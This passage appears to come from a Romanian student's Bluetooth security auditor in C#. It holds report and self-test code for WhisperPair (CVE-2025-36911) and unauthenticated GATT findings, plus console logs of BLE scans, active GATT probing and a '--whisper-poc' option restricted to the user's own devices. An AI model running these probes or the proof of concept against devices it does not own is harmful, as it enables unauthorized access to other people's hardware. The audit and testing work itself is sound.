        if (rec.Security?.WhisperPairActiveConfirmed == true)
        {
            yield return new ReportRisk
            {
                Id = "WHISPERPAIR-CONFIRMED",
                Cve = "CVE-2025-36911",
                Title = "WhisperPair confirmat activ (Key-based Pairing)",
                Severity = "Critical",
                Confidence = "Confirmat",
                Confirmed = true,
                Signals = new List<string>
                {
                    "Răspuns primit la cerere Key-based Pairing (0xFE2C1234)",
                    "Dispozitivul nu era în modul de pairing"
                },
                Remediation = "Actualizează firmware-ul; impune ECDH + AES conform specificației Fast Pair."
            };
        }

        if (rec.Security?.FastPairUnauthenticatedReadConfirmed == true)
        {
            yield return new ReportRisk
            {
                Id = "FASTPAIR-UNAUTH-READ",
                Cve = "CVE-2025-36911",
                Title = "Serviciu Fast Pair accesibil fără autentificare",
                Severity = "High",
                Confidence = "Confirmat",
                Confirmed = true,
                Signals = new List<string> { "Citire reușită pe 0xFE2C fără pairing" },
                Remediation = "Cere bonding înainte de expunerea serviciului Fast Pair."
            };
        }

        var successfulReads = (rec.Security?.UnauthenticatedReads ?? new List<GattReadEvidence>())
            .Where(r => !r.Protected &&
                        string.Equals(r.Status, "Success", StringComparison.OrdinalIgnoreCase))
            .ToList();
        if (successfulReads.Count > 0 && !(rec.Security?.IsPaired ?? false))
        {
            foreach (var read in successfulReads)
            {
                yield return new ReportRisk
                {
                    Id = $"UNAUTH-GATT-READ-{read.RuleId}",
                    Title = "Citire neautentificată confirmată pe serviciu din reguli",
                    Severity = "High",
                    Confidence = "Confirmat",
                    Confirmed = true,
                    Signals = new List<string> { FormatReadEvidence(read) },
                    Remediation = "Impune bonding/criptare sau permisiune de citire autentificată pe caracteristicile expuse."
                };
            }
        }

        if (rec.Security != null &&
            string.Equals(rec.Security.GattAccess, "Success", StringComparison.OrdinalIgnoreCase) &&
            !rec.Security.IsPaired)
        {
            yield return new ReportRisk
            {
                Id = "OPEN-GATT",
                Title = "GATT accesibil fără pairing",
                Severity = "High",
                Confidence = "Confirmat",
                Confirmed = true,
                Signals = new List<string> { "Enumerare GATT reușită pe dispozitiv neîmperecheat" },
                Remediation = "Restrânge accesul GATT prin bonding/criptare."
            };
        }
    }

    private static string FormatReadEvidence(GattReadEvidence evidence)
    {
        string proof = evidence.Value != null
            ? $"\"{evidence.Value}\""
            : (evidence.ValueHex != null ? $"hex {evidence.ValueHex}" : "fără valoare");
        return $"regulă {evidence.RuleId}, serviciu {evidence.ServiceUuid}, " +
               $"caracteristică {evidence.CharacteristicUuid} => {proof} (status: {evidence.Status})";
    }

    private static string SeverityFor(TriageConfidence confidence) => confidence switch
    {
        TriageConfidence.Probabil => "High",
        TriageConfidence.Candidat => "Medium",
        TriageConfidence.NeevaluabilFaraTestActiv => "Low",
        _ => "Info"
    };
}
```

"\alpha01\Reporting\ReportSelfTest.cs"
```csharp
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text.Json;

namespace BluetoothAuditor;

/// <summary>
/// Teste deterministe, fără hardware, pentru Reporting Engine (SRS-04).
/// Construiesc un dispozitiv sintetic cu dovezi active confirmate și verifică
/// stările <c>Pass</c>/<c>Fail</c>/<c>Info</c>, riscurile și validitatea JSON.
/// </summary>
public static class ReportSelfTest
{
    public static IReadOnlyList<string> Run()
    {
        var results = new List<string>();

        var record = new BluetoothDeviceRecord
        {
            MacAddress = "C4022CE2AD64",
            Name = "Test Device",
            Vendor = "TestVendor",
            LastScanMode = "Active(WhisperPoc)",
            Advertisement = new PassiveAdvertisementSnapshot
            {
                LastRssi = -50,
                AddressKind = "Random-Static",
                Connectable = true
            },
            Security = new PassiveSecurityInfo
            {
                Transport = BluetoothTransport.BleAdvertising,
                IsPaired = false,
                GattAccess = "Success",
                FastPairUnauthenticatedReadConfirmed = true,
                WhisperPairActiveConfirmed = true
            }
        };
        record.Security.ExposedServices.Add("0000fe2c-0000-1000-8000-00805f9b34fb");
        record.Security.UnauthenticatedReads.Add(new GattReadEvidence
        {
            ServiceUuid = "0000fe2c-0000-1000-8000-00805f9b34fb",
            CharacteristicUuid = "0000fe2c-0000-1000-8000-00805f9b34fb-1233",
            RuleId = "WHISPERPAIR-GFPS",
            Status = "Success",
            Protected = false,
            Value = "TOKEN=DEMO-1234",
            ValueHex = "544F4B454E3D44454D4F2D31323334"
        });

        var recon = new ReconEngine(new List<VulnerabilityRule>());
        var options = ScanOptions.Parse(new[] { "--report" }).Options;
        var report = ReportEngine.Build(new[] { record }, recon, options);

        Check(results, "report.devices", report.Summary.Devices == 1);
        Check(results, "report.fail.count", report.Summary.Fail >= 3);
        Check(results, "report.confirmed.risks", report.Summary.ConfirmedRisks >= 3);
        Check(results, "report.whisper.risk",
            report.Devices[0].Risks.Any(r =>
                r.Id == "WHISPERPAIR-CONFIRMED" && r.Confirmed && r.Severity == "Critical"));
        Check(results, "report.fastpair.risk",
            report.Devices[0].Risks.Any(r => r.Id == "FASTPAIR-UNAUTH-READ" && r.Confirmed));
        Check(results, "report.open.gatt.risk",
            report.Devices[0].Risks.Any(r => r.Id == "OPEN-GATT" && r.Confirmed));
        Check(results, "report.status.mix",
            report.Devices[0].Checks.Any(c => c.Status == CheckStatus.Fail) &&
            report.Devices[0].Checks.Any(c => c.Status == CheckStatus.Info));
        Check(results, "report.dummy.read.evidence",
            report.Devices[0].Checks.Any(c =>
                c.Id == "UNAUTH-GATT-READ" &&
                c.Status == CheckStatus.Fail &&
                c.Evidence.Contains("TOKEN=DEMO-1234", StringComparison.Ordinal)));
        Check(results, "report.fastpair.dummy.value",
            report.Devices[0].Checks.Any(c =>
                c.Id == "FASTPAIR-UNAUTH-READ" &&
                c.Evidence.Contains("TOKEN=DEMO-1234", StringComparison.Ordinal)));
        Check(results, "report.dummy.read.risk",
            report.Devices[0].Risks.Any(r =>
                r.Id == "UNAUTH-GATT-READ-WHISPERPAIR-GFPS" &&
                r.Confirmed &&
                r.Signals.Any(s => s.Contains("TOKEN=DEMO-1234", StringComparison.Ordinal))));

        string json = JsonSerializer.Serialize(report);
        using var doc = JsonDocument.Parse(json);
        Check(results, "report.json.valid",
            doc.RootElement.TryGetProperty("Summary", out _) &&
            doc.RootElement.TryGetProperty("Devices", out _));

        // Un dispozitiv fără dovezi active nu trebuie să producă Fail.
        var clean = new BluetoothDeviceRecord
        {
            MacAddress = "AABBCCDDEEFF",
            Name = "Clean Device",
            Security = new PassiveSecurityInfo { IsPaired = true, GattAccess = "Success" }
        };
        var cleanReport = ReportEngine.Build(new[] { clean }, recon, options);
        Check(results, "report.clean.no.fail", cleanReport.Summary.Fail == 0);

        // Modul „patchat”: caracteristica cere criptare, deci raportul e Negativ/Protejat.
        var protectedDevice = new BluetoothDeviceRecord
        {
            MacAddress = "112233445566",
            Name = "Protected Device",
            LastScanMode = "Active",
            Security = new PassiveSecurityInfo
            {
                IsPaired = false,
                GattAccess = "InsufficientEncryption",
                UnauthenticatedReads = new List<GattReadEvidence>
                {
                    new()
                    {
                        ServiceUuid = "0000fe2c-0000-1000-8000-00805f9b34fb",
                        CharacteristicUuid = "0000fe2c-0000-1000-8000-00805f9b34fb-1233",
                        RuleId = "WHISPERPAIR-GFPS",
                        Status = "InsufficientEncryption",
                        Protected = true
                    }
                }
            }
        };
        var protectedReport = ReportEngine.Build(new[] { protectedDevice }, recon, options);
        Check(results, "report.protected.pass",
            protectedReport.Devices[0].Checks.Any(c =>
                c.Id == "UNAUTH-GATT-READ" &&
                c.Status == CheckStatus.Pass &&
                c.Title.Contains("Negativ/Protejat", StringComparison.Ordinal)));
        Check(results, "report.protected.no.confirmed.read",
            !protectedReport.Devices[0].Risks.Any(r => r.Id.StartsWith("UNAUTH-GATT-READ-", StringComparison.Ordinal)));

        // Regulile din vulnerabilities.json decid ce servicii sunt sondate.
        var rules = ReconEngine.LoadFromFile(
            Path.Combine(AppContext.BaseDirectory, "vulnerabilities.json"));
        Check(results, "rules.fastpair.service",
            rules.FindRuleForServiceUuid("0000fe2c-0000-1000-8000-00805f9b34fb")?.Id == "WHISPERPAIR-GFPS");
        Check(results, "rules.airoha.service",
            rules.FindRuleForServiceUuid("5052494d-2dab-0341-6972-6f6861424c45")?.Id == "AIROHA-RACE-2025");
        Check(results, "rules.unlisted.service",
            rules.FindRuleForServiceUuid("12345678-1234-5678-1234-56789abcdef0") is null);

        return results;
    }

    private static void Check(List<string> results, string name, bool ok)
    {
        results.Add($"{(ok ? "OK  " : "FAIL")} {name}");
    }
}
```
```

"\alpha01\Utils\NameHelper.cs"
```csharp
using System;

namespace BluetoothAuditor.Utils;

/// <summary>
/// Helper centralizat pentru normalizarea numelor de dispozitive Bluetooth.
/// Windows adaugă uneori prefixul "LE-" la dispozitivele Dual-Mode când le asociază
/// capacități BLE, chiar dacă transportul principal este Classic. Acest prefix este
/// un artefact al WinRT, nu face parte din numele real al dispozitivului.
/// Centralizarea aici permite aplicarea unitară la:
///   - ConnectedDeviceChecker (lista [CONECTAT])
///   - DeviceHistoryStore (ingestie pasivă + încărcare DB vechi)
///   - ActiveGattProber (numele citit din Generic Access 0x2A00)
/// </summary>
public static class NameHelper
{
    /// <summary>
    /// Curăță numele dispozitivului de prefixe cunoscute adăugate de Windows.
    /// Returnează "(fara nume)" pentru șiruri goale sau doar whitespace.
    /// </summary>
    public static string CleanDeviceName(string? name)
    {
        if (string.IsNullOrWhiteSpace(name))
            return "(fara nume)";

        // Elimină prefixul "LE-" pe care Windows îl adaugă la dispozitivele Dual-Mode
        if (name.StartsWith("LE-", StringComparison.OrdinalIgnoreCase) && name.Length > 3)
            return name[3..];

        return name;
    }
}
```

## Testare aplicatie (OUTPUT)

```text

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet build
Restore complete (0.8s)
  alpha0.1 net10.0-windows10.0.19041.0 succeeded (3.0s) → bin\Debug\net10.0-windows10.0.19041.0\alpha0.1.dll

Build succeeded in 4.2s

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --help
Utilizare:
  dotnet run -- [optiuni]

Optiuni disponibile:
  --help, -h               Afiseaza acest mesaj de ajutor si iese.
  --scan=<secunde>         Durata scanarii pasive BLE (implicit: 8 secunde).
  --no-scan                Sare peste scanarea BLE (analizeaza doar istoricul din devices_db.json).
  --connect[=<filtru>]     Ruleaza triajul pasiv (ReconEngine) si salveaza candidatii in recon_targets.json.
  --active-scan            Ruleaza sondarea activa GATT (enumera serviciile, citeste 0x180A si testeaza 0xFE2C) pe tintele conectabile.
  --debug                  Afiseaza detalii suplimentare in timpul scanarii si filtrarii.

Optiuni rezervate (parsate, dar inca nefolosite):
  --fast, --no-prompt, --timeout=<sec>, --enum-timeout=<sec>

Exemple:
  dotnet run -- --help
  dotnet run -- --scan=10 --debug
  dotnet run -- --no-scan --connect=2CE2AD64
  dotnet run -- --scan=6 --connect=2CE2AD64 --active-scan
  dotnet run -- --no-scan --connect=D1D32CE2AD64 --active-scan

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- h
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 27 dispozitive.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
^C
D:\GoCrazy\Licenta\Lectura\alpha01>dotner run -- --scan --debug
'dotner' is not recognized as an internal or external command,
operable program or batch file.

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --scan --debug
[EROARE] Argumente invalide:
  - Opțiunea --scan necesită o valoare (ex: --scan=10).

Utilizare:
  dotnet run -- [optiuni]

Optiuni disponibile:
  --help, -h               Afiseaza acest mesaj de ajutor si iese.
  --scan=<secunde>         Durata scanarii pasive BLE (implicit: 8 secunde).
  --no-scan                Sare peste scanarea BLE (analizeaza doar istoricul din devices_db.json).
  --connect[=<filtru>]     Ruleaza triajul pasiv (ReconEngine) si salveaza candidatii in recon_targets.json.
  --active-scan            Ruleaza sondarea activa GATT (enumera serviciile, citeste 0x180A si testeaza 0xFE2C) pe tintele conectabile.
  --debug                  Afiseaza detalii suplimentare in timpul scanarii si filtrarii.

Optiuni rezervate (parsate, dar inca nefolosite):
  --fast, --no-prompt, --timeout=<sec>, --enum-timeout=<sec>

Exemple:
  dotnet run -- --help
  dotnet run -- --scan=10 --debug
  dotnet run -- --no-scan --connect=2CE2AD64
  dotnet run -- --scan=6 --connect=2CE2AD64 --active-scan
  dotnet run -- --no-scan --connect=D1D32CE2AD64 --active-scan

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --scan=10 --debug
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 27 dispozitive.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
[PASIV] (fara nume) (EBC76416B098) | -74 dBm | Random-Static
[PASIV] (fara nume) (1CAF4A0EF819) | -80 dBm | Public
[PASIV-SKIP] (fara nume) (434BCD813F67) | -81 dBm | Random-Resolvable(RPA)
[PASIV] (fara nume) (A457A0DA601D) | -84 dBm | Public
[PASIV] (fara nume) (F91D4274251E) | -85 dBm | Random-Static
[PASIV] (fara nume) (E6393017B5CA) | -85 dBm | Random-Static
[PASIV] (fara nume) (84C0EF472EB8) | -88 dBm | Public
[PASIV] (fara nume) (C0238D60E55F) | -91 dBm | Public
[PASIV] (fara nume) (4C57394A0193) | -95 dBm | Public
[PASIV-SKIP] (fara nume) (476C883AFE9D) | -96 dBm | Random-Resolvable(RPA)
[PASIV-SKIP] (fara nume) (77DEB1715380) | -98 dBm | Random-Resolvable(RPA)
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 10129 ms | observate: 11, persistate: 8, rotative ignorate: 3.
[REZULTAT] Dispozitive in sesiune: 8 (afisate/analizate: 8)

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --no-scan --connect --debug
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 35 dispozitive.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 89 ms | observate: 0, persistate: 0, rotative ignorate: 0.
[REZULTAT] Dispozitive din istoric (--no-scan): 35 (afisate/analizate: 35)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 4 candidati din 35 dispozitive
=================================================================
[TARGET] Philips TAT3509(BLE) (DDB52CE2AD64) | BLE (advertising pasiv) | RSSI: -37 dBm
   -> [Probabil] Unauthenticated GATT Exposure or Weak Pairing Protection (CWE-287 / CWE-306)
      Semnale: GATT accesibil (Success) fara pairing/bonding
      Pas activ: Enumerare caracteristici GATT cu proprietati Read/Write fara criptare sau downgrade Just Works.
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x024000; Google Fast Pair Model ID detectat: FastPair_ModelID:0x024000
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
[TARGET] Philips TAT3509(BLE) (D86C2CE2AD64) | BLE (advertising pasiv) | RSSI: -39 dBm
   -> [Probabil] Unauthenticated GATT Exposure or Weak Pairing Protection (CWE-287 / CWE-306)
      Semnale: GATT accesibil (Success) fara pairing/bonding
      Pas activ: Enumerare caracteristici GATT cu proprietati Read/Write fara criptare sau downgrade Just Works.
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x184000; Google Fast Pair Model ID detectat: FastPair_ModelID:0x184000
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
[TARGET] Philips TAT3509 (189C2C39063D) | BLE (advertising pasiv) | RSSI: -42 dBm
   -> [Probabil] Unauthenticated GATT Exposure or Weak Pairing Protection (CWE-287 / CWE-306)
      Semnale: GATT accesibil (Success) fara pairing/bonding
      Pas activ: Enumerare caracteristici GATT cu proprietati Read/Write fara criptare sau downgrade Just Works.
[TARGET] Hue Play (D18D72B9D9E9) | BLE (advertising pasiv) | RSSI: -93 dBm
   -> [Probabil] Unauthenticated GATT Exposure or Weak Pairing Protection (CWE-287 / CWE-306)
      Semnale: GATT accesibil (Success) fara pairing/bonding
      Pas activ: Enumerare caracteristici GATT cu proprietati Read/Write fara criptare sau downgrade Just Works.
=================================================================
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --no-scan --connect --debug
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 90 ms | observate: 0, persistate: 0, rotative ignorate: 0.
[REZULTAT] Dispozitive din istoric (--no-scan): 0 (afisate/analizate: 0)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 0 candidati din 0 dispozitive
=================================================================
Niciun dispozitiv nu a declansat regulile din vulnerabilities.json.
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet build
Restore complete (0.6s)
  alpha0.1 net10.0-windows10.0.19041.0 succeeded (0.3s) → bin\Debug\net10.0-windows10.0.19041.0\alpha0.1.dll

Build succeeded in 1.1s

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --scan=10 --debug
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
[PASIV] (fara nume) (1CAF4A0EF819) | -71 dBm | Public
[PASIV] (fara nume) (EBC76416B098) | -74 dBm | Random-Static
[PASIV] (fara nume) (A457A0DA601D) | -86 dBm | Public
[PASIV] (fara nume) (84C0EF472EB8) | -89 dBm | Public
[PASIV] (fara nume) (C0238D60E55F) | -91 dBm | Public
[PASIV] (fara nume) (4C57394A0193) | -93 dBm | Public
[PASIV-SKIP] (fara nume) (77DEB1715380) | -99 dBm | Random-Resolvable(RPA)
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 10154 ms | observate: 7, persistate: 6, rotative ignorate: 1.
[REZULTAT] Dispozitive in sesiune: 6 (afisate/analizate: 6)

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --no-scan --connect --debug
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 6 dispozitive.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 88 ms | observate: 0, persistate: 0, rotative ignorate: 0.
[REZULTAT] Dispozitive din istoric (--no-scan): 6 (afisate/analizate: 6)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 0 candidati din 6 dispozitive
=================================================================
Niciun dispozitiv nu a declansat regulile din vulnerabilities.json.
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --scan=10 --connect --active-scan --debug
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 6 dispozitive.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
[PASIV] (fara nume) (EEC468D8D902) | -73 dBm | Random-Static
[PASIV] (fara nume) (E6393017B5CA) | -77 dBm | Random-Static
[PASIV] (fara nume) (1CAF4A0EF819) | -79 dBm | Public
[PASIV] (fara nume) (F91D4274251E) | -84 dBm | Random-Static
[PASIV] (fara nume) (A457A0DA601D) | -89 dBm | Public
[PASIV] (fara nume) (84C0EF472EB8) | -90 dBm | Public
[PASIV] (fara nume) (C0238D60E55F) | -90 dBm | Public
[PASIV] (fara nume) (4C57394A0193) | -92 dBm | Public
[PASIV] (fara nume) (543AD684961F) | -99 dBm | Public
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 10128 ms | observate: 9, persistate: 9, rotative ignorate: 0.
[REZULTAT] Dispozitive in sesiune: 9 (afisate/analizate: 9)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 0 candidati din 9 dispozitive
=================================================================
Niciun dispozitiv nu a declansat regulile din vulnerabilities.json.
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

[ACTIVE] Pornire sondare GATT...
[INFO] ================================================
[INFO] PENTRU REZULTATE CORECTE, ASIGURĂ-TE CĂ:
[INFO]   1. Ținta BLE NU este conectată la laptop
[INFO]   2. Ținta BLE NU este conectată la alt dispozitiv (telefon)
[INFO]   3. Ținta este în mod discoverable/pairing (dacă e necesar)
[INFO]   4. Ținta este în raza de acoperire (RSSI > -70 dBm ideal)
[INFO] ================================================


[ACTIVE] Sondare A457A0DA601D ((fara nume))...
  Transport: BLE (advertising pasiv)
  RSSI: -89 dBm | AddressKind: Public
  -> Tentativa conectare la A457A0DA601D ((fara nume))...
  -> Tip adresă: Public, Timeout: 15s, Retry: 3
  -> Încercarea 1/3...
  -> Conectare reușită la încercarea 1.
  -> Încercare enumerare servicii 1/3...
  -> Enumerare servicii eșuată: Unreachable
  -> Încercare enumerare servicii 2/3...
  -> Enumerare servicii eșuată: Unreachable
  -> Încercare enumerare servicii 3/3...
  -> Enumerare servicii eșuată: Unreachable
  -> Acces GATT esuat: Unreachable
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json

[ACTIVE] Sondare GATT finalizata (1 dispozitive sondate). Istoricul devices_db.json a fost actualizat.

[RECON] Rulare triaj actualizat după sondarea activă...
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 0 candidati din 9 dispozitive
=================================================================
Niciun dispozitiv nu a declansat regulile din vulnerabilities.json.
[RECON] Candidati actualizati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet build
Restore complete (0.6s)
  alpha0.1 net10.0-windows10.0.19041.0 failed with 1 error(s) (2.2s)
    D:\GoCrazy\Licenta\Lectura\alpha01\Program.cs(167,107): error CS0023: Operator '?' cannot be applied to operand of type 'bool'

Build failed with 1 error(s) in 3.1s

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet build
Restore complete (0.6s)
  alpha0.1 net10.0-windows10.0.19041.0 succeeded (0.8s) → bin\Debug\net10.0-windows10.0.19041.0\alpha0.1.dll

Build succeeded in 1.7s

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --help
Utilizare:
  dotnet run -- [optiuni]

Optiuni disponibile:
  --help, -h               Afiseaza acest mesaj de ajutor si iese.
  --scan=<secunde>         Durata scanarii pasive BLE (implicit: 8 secunde).
  --no-scan                Sare peste scanarea BLE (analizeaza doar istoricul din devices_db.json).
  --connect[=<filtru>]     Ruleaza triajul pasiv (ReconEngine) si salveaza candidatii in recon_targets.json.
  --active-scan            Ruleaza sondarea activa GATT (enumera serviciile, citeste 0x180A si testeaza 0xFE2C) pe tintele conectabile.
  --whisper-poc[=<MAC>]    PoC WhisperPair (CVE-2025-36911): scrie Key-based Pairing si citeste raspunsul. DOAR pe dispozitive proprii; necesita filtru MAC.
  --whisper-selftest       Ruleaza testele deterministe (builder/parser/AES) fara hardware Bluetooth.
  --debug                  Afiseaza detalii suplimentare in timpul scanarii si filtrarii.

Optiuni rezervate (parsate, dar inca nefolosite):
  --fast, --no-prompt, --timeout=<sec>, --enum-timeout=<sec>

Exemple:
  dotnet run -- --help
  dotnet run -- --scan=10 --debug
  dotnet run -- --no-scan --connect=2CE2AD64
  dotnet run -- --scan=6 --connect=2CE2AD64 --active-scan
  dotnet run -- --no-scan --connect=D1D32CE2AD64 --active-scan
  dotnet run -- --whisper-selftest
  dotnet run -- --scan=10 --whisper-poc=C4022CE2AD64

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --whisper-selftest
[WHISPER-POC] Teste deterministe (fără hardware Bluetooth):
  OK   RAW.request.length
  OK   RAW.type
  OK   RAW.flags
  OK   RAW.address
  OK   RAW.salt.is.nonzero
  OK   RAW.secret.padding
  OK   RETRO.flags
  OK   RETRO.seeker
  OK   RETRO.secret.length
  OK   EXT.flags
  OK   parse.standard
  OK   parse.extended
  OK   parse.encrypted
  OK   aes.nist.vector
  OK   aes.roundtrip
  OK   crypto.session.key
[WHISPER-POC] 16/16 teste trecute.

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --scan=10 --debug
[CONECTAT] Da, exista 1 dispozitiv(e) conectat(e) la laptop:
 - [BR/EDR] Philips TAT3509 (Bluetooth#Bluetooth38:d5:7a:be:fc:58-18:9c:2c:e2:ad:64)
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 10 dispozitive.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
  [DEBUG] Fast Pair Model ID detectat: 0x0A4000 pentru F7C02CE2AD64
[PASIV] (fara nume) (189C2C39063D) | -42 dBm | Public
[PASIV] (fara nume) (F7C02CE2AD64) | -44 dBm | Random-Static
[PASIV] (fara nume) (DA6E35178469) | -73 dBm | Random-Static
[PASIV] (fara nume) (1CAF4A0EF819) | -77 dBm | Public
[PASIV] (fara nume) (E36F15EDC718) | -79 dBm | Random-Static
[PASIV] (fara nume) (A457A0DA601D) | -88 dBm | Public
[PASIV] (fara nume) (84C0EF472EB8) | -91 dBm | Public
[PASIV] (fara nume) (4C57394A0193) | -91 dBm | Public
[PASIV-SKIP] (fara nume) (7D31B24C43C8) | -93 dBm | Random-Resolvable(RPA)
[PASIV] (fara nume) (C0238D60E55F) | -94 dBm | Public
[PASIV-SKIP] (fara nume) (70B2C7513661) | -95 dBm | Random-Resolvable(RPA)
[PASIV] (fara nume) (FD4B0CA86EE8) | -95 dBm | Random-Static
[PASIV-SKIP] (fara nume) (5DE54A86DABC) | -96 dBm | Random-Resolvable(RPA)
[PASIV] (fara nume) (543AD684961F) | -97 dBm | Public
[PASIV] HwZ_fb013d24fe002b1b1c (00A050FC16DC) | -98 dBm | Public
[PASIV-SKIP] (fara nume) (5F2B09270A89) | -99 dBm | Random-Resolvable(RPA)
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 10145 ms | observate: 16, persistate: 12, rotative ignorate: 4.
[REZULTAT] Dispozitive in sesiune: 12 (afisate/analizate: 12)

